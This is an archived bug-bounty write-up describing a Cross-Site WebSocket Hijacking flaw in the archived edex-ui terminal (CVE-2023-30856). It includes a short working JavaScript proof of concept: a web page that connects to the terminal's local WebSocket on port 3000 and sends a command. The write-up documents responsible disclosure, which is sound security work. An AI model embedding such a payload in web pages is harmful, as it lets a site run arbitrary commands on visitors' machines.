# From Browser to Shell

- **Source URL:** https://medium.com/@aufzayed/from-browser-to-shell-hacking-the-edex-ui-terminal-7dfe757893fe?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20250918135722/https://medium.com/@aufzayed/from-browser-to-shell-hacking-the-edex-ui-terminal-7dfe757893fe
- **Fetched:** 2026-12-20
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/10468 (id 10468)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# From Browser to Shell: Hacking the Edex-UI Terminal

## Introduction

Back in 2023, a friend recommended a terminal called **edex-ui**. According to its official GitHub repository, edex-ui is:

A cross-platform, customizable science-fiction terminal emulator with advanced monitoring and touchscreen support.


The repository has more than **42k stars** and **2.8k forks** on GitHub. However, the project was **archived on October 22, 2021**.

A few days after recommending the terminal, my friend mentioned reading a post claiming that *edex-ui* was insecure. He couldn’t recall the details or find the post again. Based on that lead, I began searching for any known CVEs or vulnerabilities related to the terminal. Initially, I found nothing.

After further investigation of the GitHub repository and its source code, I discovered that the terminal was vulnerable to **Cross-Site WebSocket Hijacking (CSWSH)**. This vulnerability allows a malicious website to hijack your running terminal session and execute arbitrary commands.

### Recon

My first step was to search for any CVEs, exploits, or blog posts mentioning security issues in edex-ui. No results.

Next, I explored the GitHub repository’s **Issues**, **Discussions**, and **Security** sections. Eventually, I found a discussion where a user asked the developer whether the terminal could be compromised by malicious websites through WebSockets. The developer’s reply was:

In theory, yes, a malicious website could connect to edex’s internal WebSocket connection via client-side JavaScript and gain terminal access. In practice, however, the internal WebSocket server only accepts one connection, so the website has a very limited time to connect before edex’s own frontend does.


As a hacker, this statement didn’t convince me. I decided to verify whether this claim was actually true.

First, I identified the communication port by reviewing the source code — the default port was **3000**.

Next, I needed to determine the message format. Using **Wireshark** and filtering traffic on TCP port 3000, I found that the terminal simply sends and receives **raw data** — no special syntax or protocol framing.

### Exploitation

With this information, I wrote a simple JavaScript proof-of-concept. When loaded in a browser, it connected to the WebSocket on port 3000 and sent commands directly to the terminal. After testing, it worked successfully.

```
<!DOCTYPE html>
<html>
<body>
<script>
window.onload = function() {
    let ws = new WebSocket("ws://localhost:3000");
    ws.onopen = function() {
        console.log("Connected to ws://localhost:3000");
        ws.send("whoami\r\n");
    };
    ws.onmessage = function(event) {
        console.log("Received:", event.data);
    };
    ws.onerror = function(err) {
        console.error("WebSocket error:", err);
    };
    ws.onclose = function() {
        console.log("Connection closed");
    };
};
</script>
</body>
</html>
```
While preparing this write-up, I also used ChatGPT to create a more polished exploit for demonstration purposes. As shown in the following screenshots, it is indeed possible to execute arbitrary commands via our exploit.

### Conclusion

After reporting the issue on GitHub, the developer responded by opening an official **security advisory** and requesting a CVE assignment. The vulnerability was assigned **CVE-2023–30856**. Unfortunately, since the project had been archived long before, no security patch was released.

If you’re using edex-ui, be aware that malicious websites could hijack your terminal. Consider switching to a secure alternative or isolating edex-ui from untrusted web content.
